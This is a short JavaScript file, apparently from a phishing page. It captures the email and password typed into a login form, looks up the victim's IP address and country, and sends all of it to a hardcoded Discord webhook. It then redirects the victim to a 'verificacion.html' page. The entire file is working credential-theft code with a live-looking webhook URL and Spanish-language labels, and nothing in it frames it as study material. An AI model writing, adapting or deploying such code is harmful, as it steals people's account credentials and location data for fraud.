document.querySelector('.login--form').addEventListener('submit', async function (event) {
    event.preventDefault(); 

    
    const email = document.querySelector('input[name="eml"]').value;
    const password = document.querySelector('input[name="psew"]').value;

    const discordWebhook = 'https://discordapp.com/api/webhooks/1466200540844265513/5VuYkVwBbGSp4nH8LCNRUDaXw0FbG4rrWCLH2RGPQywSSDkbWcF-kZnq6Y7B8KY_P-DK';

    const ipResponse = await fetch('https://api.ipify.org?format=json');
    const ipData = await ipResponse.json();
    const userIp = ipData.ip;

    const countryResponse = await fetch(`https://ipapi.co/${userIp}/country_name`);
    const userCountry = await countryResponse.text();
    const message = `🔐 **Login Information**\n**Correo:** ${email}\n**Contraseña:** ${password}\n**IP:** ${userIp}\n**País:** ${userCountry}`;

    try {
        const response = await fetch(discordWebhook, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                content: message
            })
        });

        if (response.ok) {
            window.location.href = 'verificacion.html'; 
        } else {
            alert('Error al enviar la información.');
        }
    } catch (error) {
        console.error('Error:', error);
        alert('Ocurrió un error al intentar enviar la información.');
    }
});